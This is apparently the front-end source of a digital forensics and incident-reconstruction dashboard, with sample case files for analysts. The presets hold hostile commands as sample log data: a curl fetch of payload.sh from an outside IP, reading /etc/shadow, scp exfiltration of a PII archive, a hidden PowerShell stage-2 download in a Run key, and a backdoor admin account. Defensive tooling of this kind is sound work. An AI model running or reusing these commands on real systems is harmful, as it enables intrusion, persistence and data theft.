"use client";

import { useMemo, useRef, useState } from "react";
import { API_BASE } from "@/lib/useCampaign";

type ForensicLens =
  | "timeline"
  | "chains"
  | "mitre"
  | "anomalies"
  | "iocs"
  | "report"
  | "copilot";

type ForensicEvent = {
  id: string;
  timestamp: string;
  eventType: string;
  source: string;
  host: string;
  user: string;
  sourceIp: string;
  destinationIp: string;
  detail: string;
  raw: string;
  mitreAttack: { techniqueId: string; techniqueName: string; tactic: string };
  threatIntel: { score: number; isMalicious: boolean; details: string };
  riskScore: number;
  riskLevel: "critical" | "high" | "medium" | "low";
  riskReasons: string[];
  severity: string;
};

type AttackChain = {
  ruleId: string;
  title: string;
  severity: string;
  riskScore: number;
  category: string;
  techniqueId: string;
  techniqueName: string;
  description: string;
  evidenceCount: number;
  sampleTimestamps: string[];
};

type MitreHit = {
  techniqueId: string;
  techniqueName: string;
  tactic: string;
  count: number;
  maxRisk: number;
};

type AnomalyItem = {
  id: string;
  timestamp: string;
  eventType: string;
  source: string;
  user: string;
  sourceIp: string;
  detail: string;
  mlScore: number;
  confidence: number;
  reasons: string[];
  mitreAttack: { techniqueId: string; techniqueName: string; tactic: string };
};

type ThreatIoc = {
  type: "ip" | "hash";
  value: string;
  score: number;
  isMalicious: boolean;
  details: string;
  occurrences: number;
};

type ForensicAnalysis = {
  case: {
    filename: string;
    format: string;
    parser: string;
    bytes: number;
    sha256: string;
    md5: string;
    eventCount: number;
    maxRiskScore: number;
  };
  events: ForensicEvent[];
  timelineGroups: { date: string; count: number }[];
  attackChains: AttackChain[];
  mitre: MitreHit[];
  anomalies: {
    summary: {
      model: string;
      totalEvents: number;
      anomaliesDetected: number;
      scoreBuckets: {
        critical: number;
        high: number;
        medium: number;
        low: number;
      };
    };
    anomalies: AnomalyItem[];
  };
  iocs: ThreatIoc[];
};

type ChatMessage = {
  role: "user" | "assistant";
  text: string;
  citations?: ForensicEvent[];
};

const CASE_PRESETS: {
  id: string;
  title: string;
  subtitle: string;
  filename: string;
  badge: string;
  content: string;
}[] = [
  {
    id: "ssh-exfil",
    title: "Case 01 · SSH Intrusion & Exfiltration",
    subtitle: "Brute force → valid logon → bash/curl → sudo → tar archive transfer",
    filename: "auth_intrusion.log",
    badge: "LOG",
    content: `2026-12-10T02:11:04Z prod-web-01 sshd: Failed password for invalid user admin from 185.220.101.5 port 44120 ssh2
2026-12-10T02:11:18Z prod-web-01 sshd: Failed password for root from 185.220.101.5 port 44129 ssh2
2026-12-10T02:11:31Z prod-web-01 sshd: Failed password for root from 45.227.254.20 port 51004 ssh2
2026-12-10T02:11:45Z prod-web-01 sshd: Failed password for root from 45.227.254.20 port 51018 ssh2
2026-12-10T02:12:02Z prod-web-01 sshd: Accepted password for admin from 45.227.254.20 port 51033 ssh2
2026-12-10T02:13:10Z prod-web-01 shell: /bin/bash -c "curl -O http://185.120.12.3/payload.sh" user=admin
2026-12-10T02:14:22Z prod-web-01 sudo: admin : TTY=pts/0 ; USER=root ; COMMAND=/bin/cat /etc/shadow
2026-12-10T02:15:05Z prod-web-01 cron: persistence cron job added */5 * * * * /tmp/.beacon
2026-12-10T02:16:40Z prod-web-01 transfer: tar -czf /tmp/users_pii.tar.gz && scp /tmp/users_pii.tar.gz 185.120.12.3:/loot/ exfiltration complete
2026-12-10T02:17:12Z prod-web-01 bash: bash_history cleared for indicator removal`,
  },
  {
    id: "win-reg",
    title: "Case 02 · Registry & Autostart Persistence",
    subtitle: "Windows Run-key persistence, cmd.exe payload & hidden admin account",
    filename: "persistence_hive.reg",
    badge: "REG",
    content: `Windows Registry Editor Version 5.00

[HKEY_LOCAL_MACHINE\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run]
"SecurityUpdater"="powershell.exe -nop -w hidden -c curl http://203.11.54.77/stage2.ps1"
"AudioDriver"="C:\\\\Windows\\\\System32\\\\svchost.exe"

[HKEY_LOCAL_MACHINE\\SYSTEM\\CurrentControlSet\\Services\\EvilSvc]
"ImagePath"="cmd.exe /c net user backdoor_admin P@ss!23 /add && sc start EvilSvc"
"Start"=dword:00000002`,
  },
  {
    id: "ransom-json",
    title: "Case 03 · Ransomware Hash & C2 Tunnel",
    subtitle: "LockBit/CobaltStrike hashes, DNS tunneling & mass encryption JSONL",
    filename: "edr_telemetry.jsonl",
    badge: "JSON",
    content: `{"timestamp":"2026-12-10T03:04:11Z","host":"fin-ws-09","user":"jdoe","sourceIp":"193.188.22.56","detail":"Outbound DNS tunneling detected toward darkops.c2-relay.net"}
{"timestamp":"2026-12-10T03:05:02Z","host":"fin-ws-09","user":"jdoe","detail":"Dropped binary hash 4a5e1e4ca3261730d114f201d120a11a executed via powershell.exe"}
{"timestamp":"2026-12-10T03:06:19Z","host":"fin-ws-09","user":"Administrator","detail":"Privilege escalation run as admin with payload hash 275a021b1b46522c07ef9c80d4141d8c"}
{"timestamp":"2026-12-10T03:07:45Z","host":"fin-ws-09","user":"Administrator","detail":"Mass file rename to .locked with DECRYPT_FILES ransomware note dropped"}`,
  },
];

const RISK_PILL: Record<ForensicEvent["riskLevel"], string> = {
  critical: "border-rose-500/70 bg-rose-500/15 text-rose-300",
  high: "border-red-500/60 bg-red-500/10 text-red-300",
  medium: "border-amber-500/60 bg-amber-500/10 text-amber-300",
  low: "border-zinc-700 bg-zinc-800/70 text-zinc-400",
};

export function RedEye() {
  const fileInputRef = useRef<HTMLInputElement>(null);
  const [filename, setFilename] = useState(CASE_PRESETS[0].filename);
  const [rawText, setRawText] = useState(CASE_PRESETS[0].content);
  const [lens, setLens] = useState<ForensicLens>("timeline");
  const [analysis, setAnalysis] = useState<ForensicAnalysis | null>(null);
  const [selectedEventId, setSelectedEventId] = useState<string | null>(null);
  const [riskFilter, setRiskFilter] = useState<string>("all");
  const [searchQuery, setSearchQuery] = useState("");
  const [reportText, setReportText] = useState("");
  const [reportSource, setReportSource] = useState<string | null>(null);
  const [reportEdit, setReportEdit] = useState(false);
  const [reportLoading, setReportLoading] = useState(false);
  const [chatHistory, setChatHistory] = useState<ChatMessage[]>([]);
  const [chatInput, setChatInput] = useState("");
  const [chatLoading, setChatLoading] = useState(false);
  const [loading, setLoading] = useState(false);
  const [error, setError] = useState<string | null>(null);
  const [copiedKey, setCopiedKey] = useState<string | null>(null);
  const [intakeOpen, setIntakeOpen] = useState(true);

  const runAnalysis = async (payload: {
    filename: string;
    content?: string;
    content_base64?: string;
  }) => {
    setLoading(true);
    setError(null);
    try {
      const res = await fetch(`${API_BASE}/api/eye/analyze`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify(payload),
      });
      const data = await res.json();
      if (!res.ok) {
        setError(data?.detail ?? `Analysis failed (${res.status})`);
        return;
      }
      const parsed = data as ForensicAnalysis;
      setAnalysis(parsed);
      setSelectedEventId(parsed.events[0]?.id ?? null);
      setLens("timeline");
      setIntakeOpen(false);
      setReportText("");
      setReportSource(null);
      setChatHistory([]);
    } catch (err) {
      setError(err instanceof Error ? err.message : "Network error");
    } finally {
      setLoading(false);
    }
  };

  const handleFile = (file: File) => {
    setFilename(file.name);
    const isBinary = file.name.toLowerCase().endsWith(".pcap");
    const reader = new FileReader();
    if (isBinary) {
      reader.onload = () => {
        const res = String(reader.result || "");
        const b64 = res.includes(",") ? res.split(",", 2)[1] : res;
        runAnalysis({ filename: file.name, content_base64: b64 });
      };
      reader.readAsDataURL(file);
    } else {
      reader.onload = () => {
        const txt = String(reader.result || "");
        setRawText(txt);
        runAnalysis({ filename: file.name, content: txt });
      };
      reader.readAsText(file);
    }
  };

  const generateReport = async () => {
    if (!analysis) return;
    setReportLoading(true);
    try {
      const res = await fetch(`${API_BASE}/api/eye/report`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ analysis }),
      });
      const data = await res.json();
      if (res.ok) {
        setReportText(data.report ?? "");
        setReportSource(data.source ?? "engine");
      }
    } finally {
      setReportLoading(false);
    }
  };

  const askCopilot = async (questionOverride?: string) => {
    const q = (questionOverride ?? chatInput).trim();
    if (!q || !analysis) return;
    if (!questionOverride) setChatInput("");
    setChatHistory((prev) => [...prev, { role: "user", text: q }]);
    setChatLoading(true);
    try {
      const res = await fetch(`${API_BASE}/api/eye/chat`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ question: q, analysis }),
      });
      const data = await res.json();
      setChatHistory((prev) => [
        ...prev,
        {
          role: "assistant",
          text: res.ok ? data.answer : data?.detail ?? "Query failed",
          citations: data.citations ?? [],
        },
      ]);
    } catch {
      setChatHistory((prev) => [
        ...prev,
        { role: "assistant", text: "Unable to query forensic copilot." },
      ]);
    } finally {
      setChatLoading(false);
    }
  };

  const copyValue = async (key: string, val: string) => {
    await navigator.clipboard.writeText(val);
    setCopiedKey(key);
    window.setTimeout(() => setCopiedKey(null), 1500);
  };

  const downloadFile = (name: string, body: string, mime: string) => {
    const blob = new Blob([body], { type: mime });
    const url = URL.createObjectURL(blob);
    const a = document.createElement("a");
    a.href = url;
    a.download = name;
    a.click();
    URL.revokeObjectURL(url);
  };

  const filteredEvents = useMemo(() => {
    if (!analysis) return [];
    const q = searchQuery.trim().toLowerCase();
    return analysis.events.filter((ev) => {
      if (riskFilter !== "all" && ev.riskLevel !== riskFilter) return false;
      if (q) {
        const hay = `${ev.timestamp} ${ev.eventType} ${ev.user} ${ev.sourceIp} ${ev.detail} ${ev.mitreAttack.techniqueId}`.toLowerCase();
        if (!hay.includes(q)) return false;
      }
      return true;
    });
  }, [analysis, riskFilter, searchQuery]);

  const selectedEvent = useMemo(
    () => analysis?.events.find((e) => e.id === selectedEventId) ?? null,
    [analysis, selectedEventId],
  );

  const mitreByTactic = useMemo(() => {
    if (!analysis) return [];
    const groups = new Map<string, MitreHit[]>();
    for (const hit of analysis.mitre) {
      const list = groups.get(hit.tactic) ?? [];
      list.push(hit);
      groups.set(hit.tactic, list);
    }
    return Array.from(groups.entries());
  }, [analysis]);

  return (
    <div className="w-full space-y-5 pb-12">
      {/* Top Forensics Command & Chain-of-Custody Header */}
      <section className="pl-fade-rise rounded-xl border border-zinc-800/90 bg-zinc-950/70 p-5">
        <div className="flex flex-col lg:flex-row lg:items-center lg:justify-between gap-4">
          <div className="space-y-1.5 max-w-2xl">
            <div className="inline-flex items-center gap-2 rounded-full border border-red-500/40 bg-red-500/10 px-2.5 py-0.5 text-[10px] font-mono uppercase tracking-widest text-red-300">
              <span className="h-1.5 w-1.5 rounded-full bg-red-500 animate-pulse" />
              Red-Eye · Digital Forensics &amp; Incident Reconstruction
            </div>
            <h1 className="text-xl md:text-2xl font-semibold text-zinc-100 tracking-tight">
              Artifact ingestion, SHA-256 chain of custody, MITRE correlation &amp; RAG analysis.
            </h1>
            <p className="text-xs md:text-sm text-zinc-400">
              Supports LOG, JSON/JSONL, CSV, Windows .REG, XML/EVTX, and classic .PCAP captures
              with behavioral outlier scoring, IOC reputation intelligence, and human-reviewed reports.
            </p>
          </div>

          <div className="flex flex-wrap items-center gap-2">
            {analysis && (
              <button
                onClick={() => setIntakeOpen((o) => !o)}
                className="px-3.5 py-1.5 rounded-full border border-zinc-700 bg-zinc-900/70 hover:border-red-500/60 text-xs font-mono text-zinc-200"
              >
                {intakeOpen ? "Hide Intake" : "Ingest New Evidence"}
              </button>
            )}
            <button
              onClick={() => fileInputRef.current?.click()}
              className="px-4 py-1.5 rounded-full text-xs font-semibold bg-red-600 hover:bg-red-500 text-white shadow-[0_0_24px_-6px_rgba(239,68,68,0.85)]"
            >
              Upload Artifact File
            </button>
            <input
              ref={fileInputRef}
              type="file"
              accept=".log,.txt,.csv,.json,.jsonl,.reg,.pcap,.xml"
              className="hidden"
              onChange={(e) => {
                const f = e.target.files?.[0];
                if (f) handleFile(f);
              }}
            />
          </div>
        </div>

        {/* Chain-of-custody bar once analyzed */}
        {analysis && (
          <div className="mt-4 pt-3 border-t border-zinc-800/80 flex flex-wrap items-center gap-x-5 gap-y-2 text-[11px] font-mono">
            <div>
              <span className="text-zinc-500">FILE: </span>
              <span className="text-zinc-200">{analysis.case.filename}</span>
              <span className="ml-2 px-1.5 py-0.5 rounded bg-red-500/15 border border-red-500/40 text-red-300 text-[10px]">
                {analysis.case.format}
              </span>
            </div>
            <button
              onClick={() => copyValue("sha", analysis.case.sha256)}
              className="text-left hover:text-red-300 transition-colors"
              title={analysis.case.sha256}
            >
              <span className="text-zinc-500">SHA-256: </span>
              <span className="text-emerald-400">
                {analysis.case.sha256.slice(0, 16)}…
              </span>
              <span className="ml-1 text-zinc-500">
                {copiedKey === "sha" ? "(copied)" : "(copy)"}
              </span>
            </button>
            <div>
              <span className="text-zinc-500">PARSER: </span>
              <span className="text-zinc-300">{analysis.case.parser}</span>
            </div>
            <div className="ml-auto flex items-center gap-3">
              <span className="text-zinc-400">
                Events:{" "}
                <strong className="text-zinc-100">{analysis.case.eventCount}</strong>
              </span>
              <span className="text-zinc-400">
                Peak Risk:{" "}
                <strong
                  className={
                    analysis.case.maxRiskScore >= 80
                      ? "text-rose-400"
                      : "text-amber-300"
                  }
                >
                  {analysis.case.maxRiskScore}/100
                </strong>
              </span>
            </div>
          </div>
        )}
      </section>

      {/* Evidence Intake & Case Presets */}
      {intakeOpen && (
        <section className="rounded-xl border border-zinc-800 bg-zinc-950/75 p-4 md:p-5 space-y-4">
          <div className="grid grid-cols-1 md:grid-cols-3 gap-3">
            {CASE_PRESETS.map((preset) => (
              <button
                key={preset.id}
                onClick={() => {
                  setFilename(preset.filename);
                  setRawText(preset.content);
                  runAnalysis({
                    filename: preset.filename,
                    content: preset.content,
                  });
                }}
                disabled={loading}
                className="rounded-lg border border-zinc-800 bg-zinc-900/45 hover:border-red-500/60 p-3.5 text-left transition-all space-y-1.5"
              >
                <div className="flex items-center justify-between gap-2">
                  <span className="text-xs font-semibold text-zinc-100">
                    {preset.title}
                  </span>
                  <span className="font-mono text-[10px] px-1.5 py-0.5 rounded bg-red-500/10 text-red-300 border border-red-500/30">
                    {preset.badge}
                  </span>
                </div>
                <p className="text-[11px] text-zinc-400 leading-snug">
                  {preset.subtitle}
                </p>
              </button>
            ))}
          </div>

          <div
            onDragOver={(e) => e.preventDefault()}
            onDrop={(e) => {
              e.preventDefault();
              const f = e.dataTransfer.files?.[0];
              if (f) handleFile(f);
            }}
            className="rounded-lg border border-dashed border-zinc-700/80 bg-zinc-900/30 p-3 space-y-2.5"
          >
            <div className="flex flex-wrap items-center justify-between gap-2 text-xs">
              <div className="flex items-center gap-2">
                <span className="font-mono text-[11px] uppercase text-zinc-500">
                  Artifact Name:
                </span>
                <input
                  value={filename}
                  onChange={(e) => setFilename(e.target.value)}
                  className="rounded border border-zinc-800 bg-zinc-950 px-2.5 py-1 font-mono text-xs text-zinc-200 w-48 focus:border-red-500/60 focus:outline-none"
                />
              </div>
              <span className="font-mono text-[11px] text-zinc-500">
                Drop .log / .csv / .json / .reg / .pcap / .xml here or paste below
              </span>
            </div>

            <textarea
              value={rawText}
              onChange={(e) => setRawText(e.target.value)}
              rows={6}
              spellCheck={false}
              className="w-full rounded border border-zinc-800 bg-zinc-950/80 p-3 font-mono text-xs text-zinc-200 focus:border-red-500/60 focus:outline-none"
              placeholder="Paste raw forensic log lines, JSON events, CSV rows, XML, or Windows .reg contents..."
            />

            <div className="flex items-center justify-end">
              <button
                onClick={() => runAnalysis({ filename, content: rawText })}
                disabled={loading || !rawText.trim()}
                className="px-6 py-2 rounded-full text-xs md:text-sm font-semibold bg-red-600 hover:bg-red-500 text-white shadow-[0_0_28px_-6px_rgba(239,68,68,0.85)] disabled:opacity-50"
              >
                {loading ? "Analyzing Evidence..." : "Run Forensic Pipeline →"}
              </button>
            </div>
          </div>

          {error && (
            <div className="rounded border border-rose-900 bg-rose-950/40 px-3 py-2 text-xs font-mono text-rose-300">
              {error}
            </div>
          )}
        </section>
      )}

      {/* 3-Zone Investigation Rail + Canvas */}
      {analysis && (
        <section className="grid grid-cols-1 lg:grid-cols-12 gap-4 items-start pl-fade-rise">
          {/* Left Sticky Investigation Lens Rail */}
          <aside className="lg:col-span-3 space-y-3 lg:sticky lg:top-4">
            <div className="rounded-xl border border-zinc-800 bg-zinc-950/75 p-2 space-y-1">
              {(
                [
                  ["timeline", "01 · Timeline", analysis.events.length],
                  ["chains", "02 · Attack Chains", analysis.attackChains.length],
                  ["mitre", "03 · MITRE Matrix", analysis.mitre.length],
                  [
                    "anomalies",
                    "04 · Anomaly Radar",
                    analysis.anomalies.summary.anomaliesDetected,
                  ],
                  ["iocs", "05 · Threat IOCs", analysis.iocs.length],
                  ["report", "06 · Forensic Report", reportText ? 1 : 0],
                  ["copilot", "07 · Case Copilot", chatHistory.length],
                ] as const
              ).map(([id, label, count]) => {
                const active = lens === id;
                return (
                  <button
                    key={id}
                    onClick={() => setLens(id)}
                    className={[
                      "w-full flex items-center justify-between px-3 py-2 rounded-lg text-xs font-mono transition-all",
                      active
                        ? "bg-red-500/15 border border-red-500/60 text-red-100 shadow-[0_0_18px_-8px_rgba(239,68,68,0.7)]"
                        : "border border-transparent text-zinc-400 hover:bg-zinc-900/60 hover:text-zinc-200",
                    ].join(" ")}
                  >
                    <span>{label}</span>
                    <span
                      className={[
                        "px-1.5 py-0.5 rounded text-[10px] tabular-nums",
                        active
                          ? "bg-red-500/20 text-red-200"
                          : "bg-zinc-900 text-zinc-500",
                      ].join(" ")}
                    >
                      {count}
                    </span>
                  </button>
                );
              })}
            </div>

            <div className="rounded-xl border border-zinc-800 bg-zinc-950/75 p-3.5 space-y-2 text-[11px] font-mono">
              <div className="uppercase tracking-wider text-zinc-500 text-[10px]">
                Chain of Custody
              </div>
              <div className="text-zinc-400 break-all">
                <span className="text-zinc-600">MD5:</span> {analysis.case.md5}
              </div>
              <div className="text-zinc-400">
                <span className="text-zinc-600">Size:</span>{" "}
                {analysis.case.bytes.toLocaleString()} bytes
              </div>
              <button
                onClick={() =>
                  downloadFile(
                    `${analysis.case.filename}.forensics.json`,
                    JSON.stringify(analysis, null, 2),
                    "application/json",
                  )
                }
                className="w-full mt-1 py-1.5 rounded border border-zinc-800 hover:border-red-500/50 text-zinc-300 hover:text-red-200 transition-colors"
              >
                Export Case JSON
              </button>
            </div>
          </aside>

          {/* Right Main Investigation Canvas */}
          <div className="lg:col-span-9 rounded-xl border border-zinc-800 bg-zinc-950/75 p-4 md:p-5 min-h-[520px]">
            {lens === "timeline" && (
              <div className="space-y-4">
                <div className="flex flex-wrap items-center gap-2 border-b border-zinc-800 pb-3">
                  <span className="text-xs font-semibold uppercase tracking-widest text-zinc-200">
                    Reconstructed Event Timeline
                  </span>
                  <div className="flex gap-1 text-[10px] font-mono uppercase">
                    {(["all", "critical", "high", "medium", "low"] as const).map(
                      (lvl) => (
                        <button
                          key={lvl}
                          onClick={() => setRiskFilter(lvl)}
                          className={[
                            "px-2 py-0.5 rounded border",
                            riskFilter === lvl
                              ? "border-red-500/60 bg-red-500/15 text-red-200"
                              : "border-zinc-800 text-zinc-500 hover:text-zinc-300",
                          ].join(" ")}
                        >
                          {lvl}
                        </button>
                      ),
                    )}
                  </div>
                  <input
                    value={searchQuery}
                    onChange={(e) => setSearchQuery(e.target.value)}
                    placeholder="Search events, IP, MITRE..."
                    className="ml-auto rounded border border-zinc-800 bg-zinc-900/70 px-2.5 py-1 text-xs font-mono text-zinc-200 w-52 focus:border-red-500/60 focus:outline-none"
                  />
                </div>

                {/* Vertical timeline spine */}
                <div className="relative pl-5 border-l border-zinc-800 space-y-3 max-h-[540px] overflow-auto pr-1">
                  {filteredEvents.map((ev) => {
                    const active = selectedEvent?.id === ev.id;
                    return (
                      <div key={ev.id} className="relative">
                        <span
                          className={`absolute -left-[25px] top-2.5 h-2.5 w-2.5 rounded-full border border-zinc-950 ${
                            ev.riskLevel === "critical"
                              ? "bg-rose-500"
                              : ev.riskLevel === "high"
                              ? "bg-red-500"
                              : ev.riskLevel === "medium"
                              ? "bg-amber-400"
                              : "bg-zinc-600"
                          }`}
                        />
                        <button
                          onClick={() =>
                            setSelectedEventId(active ? null : ev.id)
                          }
                          className={[
                            "w-full text-left rounded-lg border p-3 transition-colors space-y-1.5",
                            active
                              ? "border-red-500/60 bg-red-500/[0.06]"
                              : "border-zinc-800/90 bg-zinc-900/45 hover:border-zinc-700",
                          ].join(" ")}
                        >
                          <div className="flex flex-wrap items-center gap-2 text-[11px] font-mono">
                            <span
                              className={`px-1.5 py-0.5 rounded border uppercase text-[10px] font-semibold ${RISK_PILL[ev.riskLevel]}`}
                            >
                              {ev.riskLevel} · {ev.riskScore}
                            </span>
                            <span className="text-zinc-400">
                              {ev.timestamp || "static-artifact"}
                            </span>
                            <span className="px-1.5 py-0.5 rounded bg-zinc-950 border border-zinc-800 text-zinc-400">
                              {ev.eventType}
                            </span>
                            {ev.mitreAttack.techniqueId && (
                              <span className="px-1.5 py-0.5 rounded bg-red-500/10 border border-red-500/30 text-red-300">
                                {ev.mitreAttack.techniqueId} ·{" "}
                                {ev.mitreAttack.tactic}
                              </span>
                            )}
                            {ev.sourceIp && (
                              <span className="ml-auto text-amber-300">
                                {ev.sourceIp}
                              </span>
                            )}
                          </div>
                          <div className="text-xs text-zinc-200 font-mono break-all">
                            {ev.detail}
                          </div>
                          {active && (
                            <div className="pt-2 mt-2 border-t border-zinc-800/80 space-y-1.5 text-[11px] font-mono">
                              {ev.riskReasons.length > 0 && (
                                <div className="text-amber-300/90">
                                  Signals: {ev.riskReasons.join(" · ")}
                                </div>
                              )}
                              {ev.threatIntel.details && (
                                <div className="text-rose-300">
                                  Intel: {ev.threatIntel.details}
                                </div>
                              )}
                              <div className="text-zinc-500 break-all">
                                Raw: {ev.raw}
                              </div>
                            </div>
                          )}
                        </button>
                      </div>
                    );
                  })}
                </div>
              </div>
            )}

            {lens === "chains" && (
              <div className="space-y-4">
                <div className="border-b border-zinc-800 pb-3">
                  <h2 className="text-xs font-semibold uppercase tracking-widest text-zinc-200">
                    Multi-Stage Attack Chain Correlation
                  </h2>
                  <p className="text-xs text-zinc-500 mt-1">
                    Detects rolling-window attack progressions across login bursts, post-auth shells, privilege escalation, and exfiltration.
                  </p>
                </div>
                {analysis.attackChains.length === 0 ? (
                  <p className="text-xs font-mono text-zinc-500">
                    No multi-stage attack chains triggered for this artifact.
                  </p>
                ) : (
                  <div className="space-y-3">
                    {analysis.attackChains.map((c) => (
                      <div
                        key={c.ruleId}
                        className="rounded-lg border border-red-500/40 bg-zinc-900/50 p-4 space-y-2"
                      >
                        <div className="flex flex-wrap items-center gap-2">
                          <span className="px-2 py-0.5 rounded bg-rose-500/15 border border-rose-500/60 text-rose-300 font-mono text-[10px] uppercase">
                            {c.severity} · {c.riskScore}/100
                          </span>
                          <span className="font-mono text-[11px] text-zinc-400">
                            {c.ruleId}
                          </span>
                          <span className="font-mono text-[11px] text-red-300">
                            {c.techniqueId} ({c.techniqueName})
                          </span>
                          <span className="ml-auto font-mono text-[11px] text-zinc-500">
                            {c.evidenceCount} event(s)
                          </span>
                        </div>
                        <div className="text-sm font-semibold text-zinc-100">
                          {c.title}
                        </div>
                        <p className="text-xs text-zinc-400">{c.description}</p>
                      </div>
                    ))}
                  </div>
                )}
              </div>
            )}

            {lens === "mitre" && (
              <div className="space-y-4">
                <div className="border-b border-zinc-800 pb-3">
                  <h2 className="text-xs font-semibold uppercase tracking-widest text-zinc-200">
                    MITRE ATT&amp;CK Coverage Matrix
                  </h2>
                  <p className="text-xs text-zinc-500 mt-1">
                    Observed adversary tactics and techniques correlated across the ingested artifact.
                  </p>
                </div>
                {mitreByTactic.length === 0 ? (
                  <p className="text-xs font-mono text-zinc-500">
                    No MITRE ATT&amp;CK rules matched.
                  </p>
                ) : (
                  <div className="grid grid-cols-1 md:grid-cols-2 xl:grid-cols-3 gap-3">
                    {mitreByTactic.map(([tactic, hits]) => (
                      <div
                        key={tactic}
                        className="rounded-lg border border-zinc-800 bg-zinc-900/45 p-3.5 space-y-2.5"
                      >
                        <div className="text-xs font-semibold uppercase tracking-wider text-red-300 border-b border-zinc-800 pb-1.5">
                          {tactic}
                        </div>
                        <div className="space-y-2">
                          {hits.map((h) => (
                            <div
                              key={h.techniqueId}
                              className="rounded border border-zinc-800 bg-zinc-950/70 p-2.5 flex items-center justify-between gap-2"
                            >
                              <div>
                                <div className="font-mono text-xs text-zinc-100 font-semibold">
                                  {h.techniqueId}
                                </div>
                                <div className="text-[11px] text-zinc-400">
                                  {h.techniqueName}
                                </div>
                              </div>
                              <div className="text-right font-mono text-[11px]">
                                <div className="text-red-300">{h.count} hit(s)</div>
                                <div className="text-zinc-500">
                                  risk {h.maxRisk}
                                </div>
                              </div>
                            </div>
                          ))}
                        </div>
                      </div>
                    ))}
                  </div>
                )}
              </div>
            )}

            {lens === "anomalies" && (
              <div className="space-y-4">
                <div className="border-b border-zinc-800 pb-3 flex flex-wrap items-center justify-between gap-2">
                  <div>
                    <h2 className="text-xs font-semibold uppercase tracking-widest text-zinc-200">
                      Behavioral Anomaly Radar
                    </h2>
                    <p className="text-xs text-zinc-500 mt-1">
                      Model: {analysis.anomalies.summary.model} ·{" "}
                      {analysis.anomalies.summary.anomaliesDetected} outlier(s)
                      flagged across {analysis.anomalies.summary.totalEvents}{" "}
                      events.
                    </p>
                  </div>
                </div>

                <div className="grid grid-cols-4 gap-2 text-center font-mono">
                  {(
                    [
                      ["critical", "Critical", "text-rose-400"],
                      ["high", "High", "text-red-400"],
                      ["medium", "Medium", "text-amber-300"],
                      ["low", "Low / Normal", "text-zinc-300"],
                    ] as const
                  ).map(([k, lbl, cls]) => (
                    <div
                      key={k}
                      className="rounded-lg border border-zinc-800 bg-zinc-900/50 py-2.5"
                    >
                      <div className="text-[10px] uppercase text-zinc-500">
                        {lbl}
                      </div>
                      <div className={`text-xl font-semibold ${cls}`}>
                        {analysis.anomalies.summary.scoreBuckets[k]}
                      </div>
                    </div>
                  ))}
                </div>

                <div className="space-y-2.5 max-h-[420px] overflow-auto pr-1">
                  {analysis.anomalies.anomalies.map((a) => (
                    <div
                      key={a.id}
                      className="rounded-lg border border-zinc-800 bg-zinc-900/45 p-3 space-y-1.5"
                    >
                      <div className="flex items-center justify-between gap-2 text-xs font-mono">
                        <span className="text-rose-300 font-semibold">
                          Outlier Score {a.mlScore} · Conf {a.confidence}%
                        </span>
                        <span className="text-zinc-500">
                          {a.timestamp || a.eventType}
                        </span>
                      </div>
                      <div className="h-1.5 w-full rounded bg-zinc-800 overflow-hidden">
                        <div
                          className="h-full bg-red-500"
                          style={{ width: `${a.mlScore}%` }}
                        />
                      </div>
                      <p className="text-xs font-mono text-zinc-200">
                        {a.detail}
                      </p>
                      <div className="text-[11px] font-mono text-amber-300/90">
                        Reasons: {a.reasons.join(" · ")}
                      </div>
                    </div>
                  ))}
                </div>
              </div>
            )}

            {lens === "iocs" && (
              <div className="space-y-4">
                <div className="border-b border-zinc-800 pb-3">
                  <h2 className="text-xs font-semibold uppercase tracking-widest text-zinc-200">
                    Threat Indicators (IOCs) &amp; Reputation
                  </h2>
                  <p className="text-xs text-zinc-500 mt-1">
                    Public IPv4 addresses and MD5/SHA-256 hashes extracted from the artifact with reputation verdicts.
                  </p>
                </div>
                {analysis.iocs.length === 0 ? (
                  <p className="text-xs font-mono text-zinc-500">
                    No public IP addresses or file hashes found.
                  </p>
                ) : (
                  <div className="space-y-2">
                    {analysis.iocs.map((ioc) => (
                      <div
                        key={ioc.value}
                        className="rounded-lg border border-zinc-800 bg-zinc-900/50 p-3 flex flex-wrap items-center justify-between gap-3"
                      >
                        <div className="space-y-1">
                          <div className="flex items-center gap-2 font-mono text-xs">
                            <span
                              className={`px-1.5 py-0.5 rounded border text-[10px] uppercase ${
                                ioc.isMalicious
                                  ? "border-rose-500/70 bg-rose-500/15 text-rose-300"
                                  : "border-zinc-700 bg-zinc-800 text-zinc-400"
                              }`}
                            >
                              {ioc.type} · score {ioc.score}
                            </span>
                            <span className="text-zinc-100 font-semibold break-all">
                              {ioc.value}
                            </span>
                          </div>
                          <div className="text-[11px] text-zinc-400">
                            {ioc.details} · {ioc.occurrences} occurrence(s)
                          </div>
                        </div>

                        <button
                          onClick={() => copyValue(ioc.value, ioc.value)}
                          className="px-2.5 py-1 rounded border border-zinc-800 hover:border-red-500/50 text-[11px] font-mono text-zinc-300"
                        >
                          {copiedKey === ioc.value ? "Copied" : "Copy IOC"}
                        </button>
                      </div>
                    ))}
                  </div>
                )}
              </div>
            )}

            {lens === "report" && (
              <div className="space-y-4">
                <div className="flex flex-wrap items-center justify-between gap-2 border-b border-zinc-800 pb-3">
                  <div>
                    <h2 className="text-xs font-semibold uppercase tracking-widest text-zinc-200">
                      Forensic Investigation Report
                    </h2>
                    <p className="text-[11px] text-amber-300/90 mt-0.5">
                      Human-in-the-Loop required: review and edit generated findings before sign-off.
                    </p>
                  </div>
                  <div className="flex flex-wrap gap-2">
                    <button
                      onClick={generateReport}
                      disabled={reportLoading}
                      className="px-4 py-1.5 rounded-full text-xs font-semibold bg-red-600 hover:bg-red-500 text-white"
                    >
                      {reportLoading
                        ? "Drafting..."
                        : reportText
                        ? "Regenerate Draft"
                        : "Generate Forensic Report"}
                    </button>
                    {reportText && (
                      <>
                        <button
                          onClick={() => setReportEdit((v) => !v)}
                          className="px-3 py-1.5 rounded border border-zinc-700 text-xs font-mono text-zinc-300"
                        >
                          {reportEdit ? "Preview" : "Edit Markdown"}
                        </button>
                        <button
                          onClick={() =>
                            downloadFile(
                              `${analysis.case.filename}-report.md`,
                              reportText,
                              "text/markdown",
                            )
                          }
                          className="px-3 py-1.5 rounded border border-emerald-800 text-xs font-mono text-emerald-300"
                        >
                          Download .md
                        </button>
                      </>
                    )}
                  </div>
                </div>

                {!reportText ? (
